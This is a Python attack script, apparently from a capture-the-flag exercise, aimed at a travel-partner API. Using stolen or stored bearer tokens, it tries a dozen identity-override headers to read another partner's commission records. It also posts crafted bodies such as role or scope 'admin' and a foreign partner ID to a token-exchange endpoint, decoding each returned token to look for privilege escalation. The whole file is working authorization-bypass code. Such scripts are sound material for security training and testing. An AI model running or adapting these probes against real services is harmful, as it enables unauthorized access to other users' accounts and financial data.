import json, urllib.request, urllib.error, time, base64
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
ptok=open("/tmp/argus_ctf_ferrymoor/partner_token_fresh.txt").read().strip()
sess=open("/tmp/argus_ctf_ferrymoor/session_token.txt").read().strip()
def req(method,path,token=None,data=None,headers=None,raw=None):
    h={"Accept":"application/json","User-Agent":"argus/1.0"}
    if token: h["Authorization"]="Bearer "+token
    if headers: h.update(headers)
    body=None
    if data is not None: body=json.dumps(data).encode(); h.setdefault("Content-Type","application/json")
    if raw is not None: body=raw; h.setdefault("Content-Type","application/json")
    r=urllib.request.Request(BASE+path,data=body,headers=h,method=method)
    try:
        with urllib.request.urlopen(r,timeout=30) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return -1,str(e)
def jp(t):
    try:
        p=t.split(".")[1]; p+="="*(-len(p)%4); return json.loads(base64.urlsafe_b64decode(p))
    except Exception as e: return {"err":str(e)}

print("== header overrides on commissions (token sub=M, asking V) ==")
for hk in ["X-Partner-Id","X-Partner","X-Partner-ID","X-Account-Id","X-User-Id","X-Sub","X-Forwarded-User","X-Remote-User","X-Auth-Partner","X-Fm-Partner","X-Partner-Sub","X-Original-URL"]:
    hv="PA-3RYPFXUC" if hk!="X-Original-URL" else "/api/partner/v1/commissions?partner=PA-3RYPFXUC"
    s,b=req("GET","/api/partner/v1/commissions?partner=PA-3RYPFXUC",ptok,headers={hk:hv})
    print(f"{hk:18s} -> {s} {b[:90]}")
    time.sleep(0.35)
print("== header overrides on commissions (no partner param) ==")
for hk in ["X-Partner-Id","X-Partner","X-Sub","X-Forwarded-User"]:
    s,b=req("GET","/api/partner/v1/commissions",ptok,headers={hk:"PA-3RYPFXUC"})
    print(f"{hk:18s} -> {s} {b[:90]}")
    time.sleep(0.35)

print("== token exchange bodies (session token) ==")
bodies=[{},{"scope":"admin"},{"scope":"partner admin"},{"partner":"PA-3RYPFXUC"},{"sub":"PA-3RYPFXUC"},
{"partner_id":"PA-3RYPFXUC"},{"account_type":"admin"},{"role":"admin"},{"agency":"Nettlewharf Travel"},
{"scope":"admin","partner":"PA-3RYPFXUC"}]
for bd in bodies:
    s,b=req("POST","/api/partner/v2/tokens",sess,bd)
    jt=b
    try: jt=b.split('"token":"')[1].split('"')[0]
    except: pass
    print("body",json.dumps(bd),"->",s,"payload",jp(jt) if "." in jt else b[:160])
    time.sleep(0.5)
